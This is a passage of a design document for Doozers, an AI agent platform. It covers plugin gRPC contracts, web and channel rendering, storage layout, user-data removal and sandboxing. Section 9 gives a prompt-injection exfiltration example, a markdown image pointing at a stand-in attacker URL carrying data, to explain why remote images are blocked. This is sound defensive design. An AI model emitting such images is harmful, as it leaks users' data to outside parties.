- A blank value (`null`, or a string of only whitespace) means the setting is unset: it fails
  `required`, isn't type-checked, and is left out of the config the plugin gets.
- A receiver reads a type it doesn't know as unchecked: the field is kept and can be required, but
  its value isn't type-checked.
- A key is a name in the instance's config object, or a dotted path to a name in nested objects
  (`imap.host`), so a plugin keeps a config table that groups settings.
- `declares_instance_fields` announces the list, though a non-empty list counts as declared without
  it. Without either the core doesn't check the settings, as for a plugin built before the field
  existed. With the announcement and an empty list, any setting is refused.
- The core checks that a list is well formed, then that the settings have every required field, that
  each value has its field's type, and that every key is a field. Its errors name keys and never
  values. The plugin's own validation in `Configure` still runs after that, for what a field can't
  say.
- Built-in components and stdio toolsets declare the same fields in Rust and in `doozers.toml`
  (section 11.2), since they have no `Describe`.

### 8.3 Blobs

Attachments, images, and tool output never travel inline. The core keeps a content-addressed store
(section 11.5); plugins hold short-lived copies. Plugins never share a directory with the core or
with each other.

```proto
package doozers.types.v1;

message BlobRef {
  string id = 1;         // plugin-local handle, or the core's sha256 id
  string media_type = 2;
  uint64 size = 3;
  optional string name = 4; // file name
}
```

```proto
package doozers.plugin.v1;

message BlobChunk {
  oneof part {
    doozers.types.v1.BlobRef header = 1; // first chunk only
    bytes data = 2;                     // at most 1 MiB each
  }
}
message PutBlobRequest { BlobChunk chunk = 1; }
message PutBlobResponse { doozers.types.v1.BlobRef blob = 1; }
message GetBlobRequest { string id = 1; }
message GetBlobResponse { BlobChunk chunk = 1; }
message ReleaseBlobRequest { repeated string ids = 1; }
message ReleaseBlobResponse {}
```

- Inbound: an event or tool result carries the plugin's `BlobRef`. The `Remote*` adapter calls
  `GetBlob`, stores the bytes, and then calls `ReleaseBlob`. The plugin keeps a blob until it's
  released; nothing is freed implicitly.
- Outbound: the adapter calls `PutBlob` and puts the returned handle in `Send` or `Complete`. The
  handle stays valid until the RPC that used it ends.
- Limits: the core refuses a `GetBlob` larger than the instance's `max_blob` (default 50 MiB) and
  stops a transfer that exceeds its header's `size`.

### 8.4 Provider

A provider plugin serves `ProviderService` next to `PluginService`. Each instance has its own
process or connection (section 7.2), and its settings are the ones its `Describe` declares
(`instance_fields`, section 8.2). `ConfigureResponse.identity_namespace` is empty. The core calls
`ListModels` whenever it needs the models, and `Complete` once per request.

```proto
package doozers.provider.v1;

service ProviderService {
  rpc ListModels(ListModelsRequest) returns (ListModelsResponse);
  rpc Complete(CompleteRequest) returns (stream CompleteResponse);
}

message ProviderCapabilities {
  repeated string media_types = 1; // accepted, e.g. "image/png", "application/pdf"
  bool reasoning = 2;
}

message ModelInfo {
  string id = 1;
  optional string display_name = 2;
  optional uint32 context_window = 3;
  optional uint32 max_output_tokens = 4;
  repeated string media_types = 5;
  bool reasoning = 6;
}

message CompleteRequest {
  string model = 1;
  repeated doozers.types.v1.Block system = 2;
  repeated doozers.types.v1.Message messages = 3;
  repeated doozers.types.v1.ToolSpec tools = 4;
  doozers.types.v1.GenerationParams params = 5; // max_tokens, temperature, reasoning budget, caching
}

message CompleteResponse {
  oneof event {
    BlockStart block_start = 1;        // index, kind, and for a tool use its id and name
    TextDelta text_delta = 2;
    ToolInputDelta tool_input_delta = 3;
    ReasoningDelta reasoning_delta = 4;
    BlockStop block_stop = 5;          // carries the complete doozers.types.v1.Block
    doozers.types.v1.Usage usage = 6;
    Stop stop = 7;
  }
}
```

- The events are those of the `Provider` trait (section 4.4) and keep its order: a block is a
  `BlockStart`, deltas for its index, and a `BlockStop` with the whole block, and the `Stop` comes
  last.
- Media in the request are blobs (section 8.3). The core uploads each distinct blob with `PutBlob`
  before `Complete`, puts the returned handles in the blocks, and the plugin keeps them until the
  call ends, which is also when the stream is dropped.
- Failures are statuses. `UNAVAILABLE` is a failure that may pass on its own, whether `Complete`
  fails to start or the stream ends in it. The core treats `CANCELLED`, `DEADLINE_EXCEEDED`, and
  `UNKNOWN` the same, since a plugin that restarts mid-call gives it those. A plugin's own other
  failures are `INTERNAL`, and `INVALID_ARGUMENT` and `NOT_FOUND` are the request's fault. None of
  those three is retryable.
- Dropping the call cancels the completion. The core calls `ListModels` and each `Complete` with a
  deadline, and limits how many `Complete` calls an instance has open (the plugin table's `deadline`
  and `concurrency`).

### 8.5 Channel

`Events` is bidirectional: the plugin sends events, the core sends acks. Delivery is at least once.

- Each event has an id unique within the instance. Ids should survive a restart of the source:
  `Message-ID` or `UIDVALIDITY:UID` for email, the WhatsApp message id.
- The core inserts the whole event into the `inbox` table (section 11.4), deduplicating on
  (instance, event id) in the same transaction, and only then acks. An acked event is never lost.
- Dedupe keys are kept for 30 days.
- The plugin keeps unacked events and resends them when `Events` is reopened. Plugins for push
  sources (WhatsApp, IRC) write unacked events to their data directory first, so a plugin crash
  doesn't lose them; the SDK does this. A plugin whose source can replay (IMAP) may keep a cursor
  instead.

```proto
package doozers.channel.v1;

service ChannelService {
  rpc Events(stream EventsRequest) returns (stream EventsResponse);
  rpc Send(SendRequest) returns (SendResponse);
}

message ChannelCapabilities {
  OutputMode output = 1;  // DELTAS or BLOCKS
  reserved 2, 3;          // message edits and webhooks: deferred
  bool can_initiate = 4;  // can start a conversation with an identity (SendRequest.recipient)
}
message EventsRequest { oneof request { EventAck ack = 1; } } // core to plugin
message EventAck { string event_id = 1; }
message EventsResponse { ChannelEvent event = 1; }               // plugin to core

message ChannelEvent {
  string event_id = 1;
  oneof event {
    InboundMessage message = 2;
    ChannelStatus status = 3;
  }
}

message InboundMessage {
  doozers.types.v1.ConversationRef conversation = 1; // id, kind (direct/group), optional title
  string sender = 2;              // native identifier (section 3.3)
  optional string sender_display_name = 3;
  string text = 4;
  repeated doozers.types.v1.BlobRef attachments = 5;
  optional string reply_to = 6;
  google.protobuf.Timestamp sent_at = 7;
  bool sender_authenticated = 8;  // false: the core drops the message
  repeated string sender_aliases = 9; // other ids for the same sender, e.g. a WhatsApp LID
  optional string message_id = 10; // the message's own id, for reply_to; may differ from event_id
}

// Shown in `doozers status`, ListPlugins, and an admin page that renders QR codes.
message ChannelStatus {
  oneof state {
    Connected connected = 1;
    NeedsAuth needs_auth = 2;     // qr payload, pair code, or URL, with an expiry
    string error = 3;
  }
}

message SendRequest {
  oneof target {
    string conversation_id = 1;   // reply into an existing conversation
    string recipient = 6;         // native identifier; needs capabilities.can_initiate
  }
  string markdown = 2;           // CommonMark; the channel renders it
  repeated doozers.types.v1.BlobRef attachments = 3; // handles from PutBlob
  optional string reply_to = 4;
  reserved 5;                    // editing a sent message: deferred
}
message SendResponse { string message_id = 1; } // or UNAVAILABLE: recipient unreachable
```

Proactive sends (jobs, approval prompts for job turns, login codes) go to a specific identity
through `recipient`. For IRC the plugin resolves a services account to its current nick and refuses
with `UNAVAILABLE` if the account isn't online, so a message never goes to whoever holds a stale
nick. The outbox retries until the row expires (section 6.11).

### 8.6 Toolsets

Toolsets have no gRPC contract; they speak MCP (section 7.10). The core targets MCP spec 2025-06-18
or later, which includes elicitation.

### 8.7 Admin

The core serves `doozers.admin.v1.AdminService` on `<root>/run/admin.sock` (mode 0600). The
`doozers` CLI and the web admin pages are its clients: the CLI over the socket, the web admin pages
in-process behind the web login. Every call on the socket needs the token in
`<root>/run/admin.token` (mode 0600, outside every plugin's grants), because file modes don't
separate the core from its plugins, which run as the same user.

| Area     | RPCs                                                                      |
| -------- | ------------------------------------------------------------------------- |
| Daemon   | `Status` (last config error, each plugin's sandbox ABI and channel status) |
| Plugins  | `ListPlugins`, `RestartPlugin`                                            |
| Users    | `ListUsers`, `LinkIdentity`, `UnlinkIdentity`, `ExportUser`, `ForgetUser` |
| Pairing  | `ListPairings`, `ApprovePairing`, `DenyPairing`                           |
| Sessions | `ListSessions`, `ResetSession`                                            |
| Web      | `CreateLoginLink`                                                         |
| Usage    | `UsageReport`                                                             |
| Backup   | `Backup`                                                                  |

v1 reads config at startup and has no reload RPC; reload is deferred (D28). The Users and Pairing
RPCs belong to multi-user support (section 1.1) and are added to `doozers.admin.v1` with it.

The web UI's agent pages (list an agent's configuration and files, create, edit, and remove an
agent) are admin-only pages (section 3.1), but have no RPCs yet: they call the core's agent
management in-process. A created agent is written as `agent.toml` and `SOUL.md`, validated like
startup config, and added to the running configuration without a reload; nothing else changes until
a restart. An edit changes only the keys the form manages (`name`, `models`, `tools`, `ask`,
`environments`, and the limits and policies of its "Advanced" section) and `SOUL.md`, in place:
everything else in `agent.toml` (comments, jobs, any other key) stays as the owner wrote it. The
result is validated like startup config before anything is replaced, both files are replaced or
neither, and the edit is refused if the files changed on disk since the form was opened. The edited
agent replaces the old one in the running configuration: chats started afterwards use it, and a
session already running keeps the tools and `system` it started with (section 6.3). Removing an
agent moves `agents/<agent>/` to `trash/agents/<agent>-<UTC time>/` (nothing is deleted, and the
trash is neither read nor backed up), takes the agent out of the running configuration, stops its
config jobs, and deletes its runtime jobs. It is refused while a stored route of the global channels
names the agent (the page lists the routes) or while the agent is working (a chat turn running or
messages queued, or a job run in progress). A route on a user's channel doesn't refuse it: it stays,
and is shown as broken on the channel's routes page. The agent is taken out of the running
configuration before its files move and checked again, and put back if work appears or the move
fails. Its sessions, messages, and usage stay in the database, inert; creating an agent with the
same id again reattaches them. Web chats can be started with a chosen agent, which routes them to it
ahead of the stored routes. Who sees which agent file is one per-viewer check: an admin sees all of
them, and `memory.db` is listed by size, not contents. Memories have their own page per agent
(`/admin/agents/<agent>/memory`), under the visibility rules of section 6.7: each signed-in user
sees and edits their own private memories and the shared ones (writing shared ones only as an admin,
or as the owner of a user agent), and an admin also sees and edits each group conversation's
memories there.

The route pages (list, add, edit, remove, and reorder the routes of section 6.1) are admin-only
admin pages too, also without RPCs: they call the core's route management in-process, and a change
applies to the next inbound message.

### 8.8 Environment

An environment plugin gives an agent isolated workspaces and serves the primitives that the core's
workspace tools (`bash`, `read`, `write`, `edit`, `find`, `grep`) are built on. It serves
`doozers.environment.v1.EnvironmentService` next to the base service, with `PLUGIN_KIND_ENVIRONMENT`
and an empty `EnvironmentCapabilities` in `Describe`. The core keeps the tools generic: each plugin
decides how to run a command or a search.

| RPC               | Purpose                                                                   |
| ----------------- | ------------------------------------------------------------------------- |
| `Info`            | The JSON Schema of the options `CreateWorkspace` takes; the model sees it  |
| `CreateWorkspace` | Creates a workspace under an id the core chose (1 to 64 of `a-z`, `0-9`, `-`) |
| `DeleteWorkspace` | Deletes a workspace and its files; succeeds if it is gone already          |
| `StartWorkspace`  | Makes it ready, starting or recreating what it runs on; the core calls it before each workspace tool call, and the `StartOutcome` (running, started, recreated, with a `detail` for the model) is the lifecycle notice |
| `StopWorkspace`   | Stops its processes and keeps its files                                    |
| `ListWorkspaces`  | Every workspace, with disk use, display-ready `details`, and the free space where they live |
| `Exec`            | Server stream: stdout and stderr pieces, then one exit (code, `timed_out`, `dropped_bytes`). The request carries the timeout and an output cap. Cancelling the call kills the command and everything it started |
| `ReadFile`, `WriteFile` | Read up to `max_bytes` of a file; write a file, creating parent directories |
| `Find`, `Grep`    | Glob and regular expression searches that skip `.git` and ignored files     |

Errors are gRPC statuses whose messages the core may show the model: `INVALID_ARGUMENT` for a
refused request, `NOT_FOUND` for a missing workspace or path, `UNAVAILABLE` when the plugin's
backend can't be reached. In `doozers-types` the service is the `Environment` trait, which the
plugin SDK serves and the core's gRPC adapter implements, so core tests can use fakes.

## 9. HTTP and web

- The core runs one HTTP server, built on `axum` (already a dependency through `tonic`'s router),
  for web chat, the admin pages, and the login flow.
- Webhooks are deferred: IRC, IMAP, and WhatsApp all open outbound connections, so no v1 channel
  needs them. When a webhook-based channel is added, webhooks must get their own listener, so
  they're a different origin from the web UI and admin pages. Forwarding to the channel
  (`HandleWebhook`) removes `Cookie`, `Authorization`, and the trusted-proxy identity header, and
  responses get `Content-Security-Policy: sandbox` and `X-Content-Type-Options: nosniff`, with
  `Set-Cookie` dropped.
- Pages are server-rendered with `askama` templates compiled into the binary. Live output uses
  server-sent events. The only JavaScript is a vendored copy of `htmx` and its SSE extension, plus
  one small first-party script for the new-agent form; no build step.
- Rendered agent output never loads remote content: the HTML renderer drops remote images (`data:`
  and blob-store images stay), and pages send `Content-Security-Policy: img-src 'self' data:`.
  Otherwise a prompt-injected reply like `![](https://attacker/?d=...)` would leak data with no tool
  call.
- TLS is terminated by a reverse proxy, not by Doozers.
- Login: section 3.4.

## 10. v1 channels

| Channel  | Packaging                | Receive                   | Send | Conversation id                         |
| -------- | ------------------------ | ------------------------- | ---- | --------------------------------------- |
| Web      | Built-in                 | HTTP + SSE                | SSE  | Web chat id                             |
| IRC      | `doozers-channel-irc`    | IRC connection            | IRC  | Channel name, or nick for DMs           |
| Email    | `doozers-channel-email`  | IMAP with IDLE            | SMTP | Sender + thread root (`Message-ID`/`References`) |
| WhatsApp | `doozers-channel-whatsapp` | WhatsApp Web multi-device | Same | Chat JID                                |
| Discord  | `doozers-channel-discord` | Gateway (WebSocket)       | REST | DM channel id                           |

Rendering CommonMark:

| Channel  | Output                                                                                     |
| -------- | ------------------------------------------------------------------------------------------ |
| Web      | Sanitized HTML, no remote images                                                           |
| IRC      | Plain text with IRC bold/italic codes; code blocks as plain lines; split at the line limit |
| Email    | `multipart/alternative`: HTML plus plain text; no remote images                            |
| WhatsApp | WhatsApp markup (`*bold*`, `_italic_`, `` ``` `` blocks)                                   |
| Discord  | Discord Markdown (`**bold**`, `` ``` `` blocks); tables as code blocks; 2000-char messages |

`doozers-plugin-sdk` provides these renderers (on `pulldown-cmark`) so Rust plugins share them.

WhatsApp uses the unofficial multi-device protocol as a linked device, written in Rust on
`whatsapp-rust`. If that library proves unreliable, the fallback is a Go plugin on `whatsmeow`; only
this plugin changes. Its session store lives in the plugin's data directory. Linking (QR code or
pair code) and later logouts are reported as `ChannelStatus` (section 8.5), so the operator can link
from the admin page or `doozers status`.

Discord uses a bot account on Discord's official bot API (the Gateway for receiving, REST for
sending), written in Rust on `twilight`. v1 handles direct messages only: the plugin asks for the
`DIRECT_MESSAGES` intent and no privileged one, so servers never reach it. The Gateway has no
acknowledgement, so the plugin keeps a state file in its data directory (a cursor per DM channel)
and catches up over REST after every new session, within a configurable age limit. A rejected bot
token is reported as `NeedsAuth` with the Developer Portal's address (section 8.5). See
`Docs/technical/discord.md`.

## 11. Storage

### 11.1 Data root

Everything lives under `DOOZERS_HOME`, default `~/.doozers`.

```text
~/.doozers/
  doozers.toml                  # startup settings (operator-written; section 11.2)
  secrets.toml                  # retired: read only for imports and environments' references (7.7)
  secret.key                    # mode 0600: the local secret store's key file (section 7.7)
  agents/<agent>/               # section 11.3
  users/<user>/                 # section 11.3
  skills/<skill>/SKILL.md       # global skills
  plugins/                      # plugin binaries
  data/doozers.db                 # section 11.4
  data/blobs/sha256/ab/<hash>   # section 11.5
  data/<kind>/<instance>/       # section 11.6; <kind> is channel, provider, or toolset
  backups/                      # `doozers backup` output and pre-migration snapshots
  trash/agents/<agent>-<time>/  # agents removed in the web UI (made at the first removal)
  run/admin.sock
  run/admin.token               # mode 0600; required by the admin service
  run/proxy.sock                # optional trusted-proxy listener (section 3.4)
  run/pids/<kind>/<instance>.pid      # plugin pid files
  run/sandbox/<kind>/<instance>.json  # sandbox specs (section 12.1)
  cache/                        # Describe and tool-list cache
```

Unix socket paths are limited to about 104 bytes on macOS and 108 on Linux. If `DOOZERS_HOME` makes
the admin or proxy socket path too long, the core uses a private directory under `$TMPDIR` instead.
Plugins have no socket paths (section 7.4).

No plugin is ever granted read or write access to any part of `DOOZERS_HOME` except its own
`data/<kind>/<instance>/`. Config validation rejects a grant that overlaps the rest (section 12).

### 11.2 Configuration

`doozers.toml` holds only the settings Doozers needs to start and the ones that make Doozers run a
program on the host. The operator writes them and Doozers never edits them:

- The address the web interface listens on (`[core] http_listen`).
- The default time zone for users who don't set one (`[core] timezone`).
- Security-model requirements, such as whether the sandbox is always enforced or a plugin instance
  may be configured to run unsandboxed (section 12).
- The programs Doozers launches, with their arguments, environment, and sandbox grants: plugin
  instances and stdio toolsets (section 7.10). Installing and running code on the host is an
  operator act, so a web login must not choose any of it.

Most other settings are managed by Doozers and meant to be changed in the web UI, not in files, so
Doozers creates and edits them:

- Users: stored in SQLite (section 11.4). The one user so far, the owner, is imported from `[owner]`
  (section 1.1); an admin adds users in the web UI later.
- Agents and their files: `agent.toml`, `SOUL.md`, and memories (section 11.3).
- Routes from channel identities to users and agents: identity links (section 3.2) and routing rules
  (section 6.1). Routing rules are the first of these built: they're stored in SQLite and edited in
  the web UI.
- Toolset instances: rows of the `instances` table of a toolset plugin, a stdio `[toolset.<name>]`
  table or the built-in `mcp` (a remote MCP server), managed in the web UI and the admin RPCs by the
  instance manager (section 7.10). A stdio table only defines the plugin `<name>`. A
  `[toolset.<name>]` table with `url` in `doozers.toml` is ignored with a warning at every start.
- Provider instances: rows of the `instances` table, with their plugin and settings, managed in the
  web UI by the instance manager, which toolsets reuse and channels will. A `[provider.<name>]`
  table of `doozers.toml` only defines the plugin `<name>`. An instance whose plugin isn't in
  `doozers.toml` or in the build, or whose settings stop validating, is disabled and shows why; its
  values are kept. The OpenAI-compatible provider's `models` table of per-model settings stays in
  the instance's settings beside the fields the plugin declares, and has its own section on the
  form. Channel instances that launch no program are headed for the web UI too; how they're managed
  there is not designed yet.
- The credentials the core connects to a remote plugin with (a bearer token, or OAuth client
  credentials): set on the plugin's page in the web UI and kept in the secret store (section 7.6).

Where each kind of data is stored, in SQLite or in Markdown, JSONL, or other text files under
`DOOZERS_HOME`, is decided as each is built. The secrets of a stored instance are in the secret
store, at `instances/<id>/<key>`, and set in the web UI.

Transition: the current implementation still reads the environment instances from `doozers.toml`.
Each moves to storage Doozers manages as its web UI lands; the migration isn't designed, except for
providers, toolsets, channels, routes, and the owner, which already moved. The first start imports
each `[provider.<name>]` table's `config` as the instance `<name>` of the plugin `<name>`, with its
secrets in the secret store, and records that it did (`instances_imported`). A reference in the
`config` outside the plugin's secret settings isn't imported. Every later start ignores `config` and
logs a warning for each table that still has one. Each `[channel.<name>]` table is imported the same
way, except that only its plugin can say which settings are secrets, so the instance is stored with
no settings and marked as awaiting its import: it runs on the table's `config`, supervised like any
instance, and its settings and secrets are imported when its plugin has answered `Describe`, whether
or not it could be asked at the first start. `[[routes]]` is imported once into the database and
then ignored (section 6.1), and so is `[owner]` (section 1.1): the first start creates the owner as
an `admin` user with the id `owner`, with its identities, default identity, and time zone, and
records that it did (`users_imported`), and every later start ignores `[owner]` and logs a warning
while the file still has it. An `[owner]` that is invalid stops the first start, and nothing is
imported. A fresh install has no `[owner]` and records the import anyway, so an `[owner]` added
later is ignored too. The first login (section 3.4) creates the first admin, so no bootstrap
identity stays in `doozers.toml`. Toolsets moved with an import (section 7.10), and so did the
`auth` of the remote plugin tables: the first start puts each table's credentials in the secret
store and a `plugins` row (when upgrading an existing install, a table without `auth` imports as "no
authentication"; on a fresh one it has no credentials yet) and records that it did
(`plugins_imported`), and every later start ignores `auth` and logs a warning for each one still in
the file. An `auth` that can't be read stops the first start, and nothing is imported.

The current layout has two kinds of TOML file: `doozers.toml` and `agents/<agent>/agent.toml`.
Doozers may create and edit `agent.toml` files, for example for an agent created in the web UI.

`doozers.toml`, current layout:

```toml
[core]
http_listen = "127.0.0.1:8080"
journal_mode = "wal"          # SQLite journal mode: wal (default), delete, truncate, persist (11.4)
timezone = "America/Los_Angeles"   # for users who set none; default: the system's

# Instances: [<kind>.<instance>]. A provider's or channel's `component` defaults to the instance
# name. The core uses a built-in component with that name if there is one, else the plugin
# doozers-<kind>-<component>. A provider's `config` is imported on the first start, then ignored.
[provider.anthropic]

[provider.openrouter]
component = "openai"
config = { base_url = "https://openrouter.ai/api/v1" }

[channel.web]

[channel.libera]
component = "irc"
unknown_senders = "pairing"
sandbox = { network = ["tcp:6697"] }

[channel.libera.config]
server = "irc.libera.chat:6697"
network = "libera.chat"
nick = "jeeves"
channels = ["#giles"]

# An environment: isolated workspaces for agents' workspace tools (section 8.8).
[environment.docker]
description = "A Debian container with git and build tools"
stop_after = "30m"                    # default
delete_after = "30d"                   # default
sandbox = { unix = ["/run/user/1000/podman/podman.sock"] }   # network is off by default for environments
config = { socket = "/run/user/1000/podman/podman.sock", network = "bridge" }

# A stdio toolset defines a plugin; its instances are made in the web UI (section 7.10).
[toolset.files]                        # stdio MCP server, launched under its own sandbox
command = "/opt/homebrew/bin/mcp-server-filesystem"
args = ["/Users/stephen/Documents"]
sandbox = { read = ["/Users/stephen/Documents"] }
idle_stop = "30m"
```

Each `[<kind>.<name>]` table defines the plugin `<name>` (section 7.1), and the built-ins (the
providers `anthropic` and `openai`, the channel `web`, the toolset `mcp`) need no table. Keys at the
instance level belong to the core: `component` (providers, channels, and environments), `address`,
`insecure`, `sandbox`, `unknown_senders`, `deadline`, `idle_stop`, `max_blob`, `unsandboxed`, for
environments `description`, `stop_after`, and `delete_after`, and for toolsets `command` (required),
`args`, `env`, `fields`, `skills`, `parallel`. Only the `config` table goes to a provider, channel,
or launched environment component. A `[toolset.<instance>]` table with `url` is ignored whatever
else it holds, and each start logs a warning naming it. `component` in any other
`[toolset.<instance>]` table is an error. `auth` of a remote channel or environment is read once,
for the import above, and ignored afterwards.

A key in `doozers.toml` or `agent.toml` that the core doesn't know is ignored with a startup
warning, wherever it is (`sandbox` tables, the web channel's `proxy` table, and `[[routes]]` rules
when they are imported included); a known key with a value of the wrong type stops startup, and so
does an `auth` table without a method.

`agents/<agent>/agent.toml`:

```toml
name = "Jeeves"
owner = "stephen"
models = ["anthropic/claude-sonnet-4-5"]
tools = ["memory_add", "memory_edit", "memory_forget", "memory_recall", "memory_search", "load_skill", "schedule", "github__*"]
ask = ["github__create_*"]
environments = ["docker"]    # optional: environment instances the agent may use (section 8.8)
max_iterations_jobs = 25     # interactive turns: no cap unless `max_iterations` is set
memory_cap = 2200            # characters of core memories per scope (shared, each user, each group)
approval_timeout = "10m"
idle_reset = "12h"          # optional

[[jobs]]
id = "morning"              # stable id, used by `job_runs`
cron = "0 8 * * 1-5"
prompt_file = "morning.md"
deliver_to = "stephen"
```

Reload (reopened: _Deferred, D28_): the core watches these files. After changes settle (500 ms), it
parses and validates the whole config.

- Invalid: keep running the previous config, log the error, and report it in `doozers status`.
- Valid: apply the difference. Agents apply to the next turn (routes already change at runtime in
  the web UI and aren't read from these files). A changed instance is restarted with its new config;
  a removed one is stopped; a new one is started.
- `[core]` settings such as `http_listen` need a restart; the core logs that.

Markdown files (`SOUL.md`, `USER.md`, job prompt files, skills) are read when a turn assembles its
prompt, so they need no reload.

### 11.3 Agent and user files

```text
agents/<agent>/
  agent.toml
  SOUL.md                                    # who the agent is
  morning.md                                 # a job's prompt_file (any name)
  memory.db                                  # the agent's memories (SQLite, section 6.7)
  skills/<skill>/SKILL.md                    # agent-local skills
users/<user>/
  USER.md                                    # profile, written by people, loaded in DMs only
```

- YAML front-matter is optional; no fields are required.
- `memory.db` holds every memory of the agent: shared, each user's, and each group's (section 6.7).
  It is its own SQLite database, not a table of `doozers.db`. Memory files from earlier versions
  (`MEMORY.md`, `users/<user>/MEMORY.md`, `groups/<instance>/<conversation>/MEMORY.md`) are not
  read, written, or migrated.
- `agent.toml` may set `owner`, the id of the user whose agent it is (without it the agent is
  global), and `disabled = true`, which switches the agent off for everyone (section 3.1). An
  agent's directory, `memory.db` included, belongs to its owner: removing a user deletes their
  agents' directories outright, not into `trash/agents/` (section 11.4).
- Conversation ids are percent-encoded in paths (`#giles` becomes `%23giles`).

### 11.4 SQLite

One database, `data/doozers.db`, with migrations embedded in the binary, holds everything except the
memories: each agent keeps those in its own `agents/<agent>/memory.db` (section 6.7), opened the
same way with its own migrations. Both run in WAL mode by default; `[core] journal_mode` chooses
`wal`, `delete`, `truncate` or `persist` (`memory` and `off` are refused: they risk corruption). WAL
needs shared memory, which network file systems lack, so the option is the way out there; changing
it converts the database at the next start. Writes go through one writer connection, and WAL lets
reads run beside it; in the other modes reads and the writer wait for each other and `synchronous`
is `FULL`. Main tables:

| Table          | Holds                                                                  |
| -------------- | ---------------------------------------------------------------------- |
| `users`        | The users: opaque id (the first user keeps `owner`), username, display name, role, state, time zone, default identity |
| `user_identities` | (namespace, native id) to user, with when and how it was verified (`link`, `admin`, `imported`) |
| `users_imported` | A marker that `doozers.toml`'s `[owner]` was imported                 |
| `pairings`     | Pending pairing and link codes (deferred, D49)                         |
| `sessions`     | Session key, agent, kind, start and end                                |
| `messages`     | Session, sequence, role, content blocks (JSON), metadata               |
| `summaries`    | Compaction summaries: session, covered sequence range, content         |
| `inbox`        | Every acked inbound event: instance, event id (unique), session, payload, state (`queued`, `started`, `done`, `unknown`); dedupe keys kept 30 days |
| `outbox`       | Proactive sends awaiting delivery, retried until the channel accepts them or they expire |
| `jobs`         | Runtime scheduled jobs, with their creator                             |
| `job_runs`     | Last run time per job id (config and runtime jobs)                     |
| `usage`        | Section 11.7                                                           |
| `web_sessions` | Web login sessions                                                     |
| `routes`       | The ordered routing rules (section 6.1), and a marker that `doozers.toml`'s `[[routes]]` were imported |
| `plugins`      | How the core connects to each remote plugin (section 7.6): kind, name, and the settings it owns as JSON; the credentials are in the secret store. With a marker that the `auth` of `doozers.toml` was imported |
| `workspaces`   | Environment workspaces (section 8.8): the core-assigned id, environment instance, owner (agent, channel instance, conversation, and for a direct conversation its user, or an isolated job session), options, state, last use, and when and why one was deleted |
| `search`       | FTS5 index over `messages`, maintained by triggers (section 6.7)        |

Per-user operations:

- `doozers user export <user>`: an archive of the user's DM sessions, their messages in group
  sessions, the blobs those reference, their private memories in each agent's `memory.db`,
  `USER.md`, identity links, and runtime jobs.
- Forgetting a user is an admin's **Remove** on the user pages of the web UI, not a CLI command. It
  lists what it will delete and asks first, is refused for the admin's own account and for the last
  active admin, and is refused while the user has a turn running. It disables the user first and
  deletes the user's row last, and each step does nothing when its work is done, so a removal that
  stops halfway is finished by removing the user again. It covers every table and file that holds
  the user's data:
  - Deleted: DM sessions and their summaries, the agents they own with their whole directories
    (`agent.toml`, `SOUL.md`, skills, and `memory.db`, shared memories included) and their runtime
    jobs, their private memories in each other agent's `memory.db`, `users/<user>/` (`USER.md`),
    identity links, link codes, web sessions, runtime jobs, pending approvals, their `inbox` and
    `outbox` rows, their password, passkeys, OpenID Connect connections, and invites, their SSH keys
    and everything else under `users/<user>/` in the secret store, and their direct conversations'
    workspaces.
  - In group sessions: the content of their messages is replaced with a tombstone, and summaries
    covering those messages are deleted and regenerated.
  - The `search` index is maintained by triggers, so their rows leave it with the messages.
  - Usage rows keep their token counts with the user cleared.
  - Blobs that only deleted messages referenced are left to the blob sweep (section 11.5).

Backups: copying a live SQLite file can capture a broken state (in WAL mode the main file is behind
the WAL), so `doozers backup <dir>` is the supported way: `VACUUM INTO` for the database and for
each agent's `memory.db`, plus a tar of the TOML, Markdown, and blobs. Before applying schema
migrations, the core writes the same snapshot to `backups/`, so a bad upgrade can be undone by
restoring it with the old binary. In a rollback-journal mode the snapshot runs on the writer
connection, so writes wait for it.

### 11.5 Blob store

Content-addressed files under `data/blobs/`, named by SHA-256. Messages reference blobs by id, so
repeated attachments are stored once. A periodic sweep removes blobs that nothing references (no
message, inbox or outbox row, or job) and that are older than 48 hours, so a blob in flight is never
swept.

### 11.6 Plugin state

Each launched instance gets a data directory, passed as `DOOZERS_PLUGIN_DATA`: `data/<kind>/<name>/`
for an environment or toolset, and `data/channel/<id>/` for a channel, which is keyed by the
instance's id so a rename moves nothing. It's the plugin's only writable directory; its `TMPDIR` is
inside it (section 7.4). It survives restarts and upgrades. The core never deletes it automatically,
except that removing a channel instance in the web UI deletes its directory, with its pid file,
sandbox spec, and cached `Describe`. Remote plugins keep their own state. Instances of different
kinds never share a directory, even with the same name.

### 11.7 Usage

One `usage` row per provider request: time, provider instance, model, agent, user (if any), session,
input, output, cache-read and cache-write tokens, and whether it was a fallback. Recorded only; no
budgets or limits in v1. `doozers usage` summarizes it, including the prompt cache hit rate per
agent.

## 12. Platforms and sandboxing

Linux and macOS in v1. Transport and sandbox sit behind internal traits so Windows can be added
without changing plugin contracts.

The sandbox is mandatory for plugins the core launches. If it can't be applied, the plugin doesn't
start. A per-instance `unsandboxed = true` overrides this, with a warning at every launch, if the
security settings in `doozers.toml` allow instances to opt out (section 11.2). Built-ins run in the
core and remote plugins run elsewhere, so neither is sandboxed by the core.

### 12.1 Applying it

The core never sets up a sandbox inside its own multi-threaded process. It spawns the plugin through
a trampoline, `doozers sandbox-exec <spec> -- <plugin>`: a fresh single-threaded process that builds
the Landlock ruleset (Linux) or Seatbelt profile (macOS), applies it and the seccomp filter, and
then `exec`s the plugin. The fds from section 7.4 pass through unchanged. The spec is the file
`run/sandbox/<kind>/<instance>.json`, which the core rewrites at each launch.

At startup the core checks that the sandbox works on this host (Landlock enabled, seccomp available,
`sandbox-exec` present). If not, it reports one clear error naming the cause, instead of letting
every plugin fail. This matters in containers: Docker's default seccomp profile allows the needed
syscalls, but the host kernel must have Landlock enabled.

### 12.2 Linux

Done natively in Rust, with no namespaces, so it works the same on distributions that restrict
unprivileged user namespaces. Requires kernel 5.13 or later.

Landlock restricts the filesystem, using the newest ABI the kernel offers. Lower ABIs lose
guarantees, so the core logs the effective ABI and what it lacks at each launch and in
`doozers status`, and an instance can require a minimum with `sandbox.min_abi`:

| ABI | Kernel | Adds                                                                  |
| --- | ------ | --------------------------------------------------------------------- |
| 1   | 5.13   | Filesystem read, write, execute                                       |
| 3   | 6.2    | Denying `truncate` (seccomp also denies path-based `truncate` below 3) |
| 4   | 6.7    | TCP bind and connect by port                                          |
| 6   | 6.12   | Scoping abstract Unix sockets and signals (below 6, a plugin can signal the core) |
| 9   | 7.1    | Connecting to named Unix sockets                                      |

The seccomp filter is an allowlist, starting from the syscalls in Docker's default profile
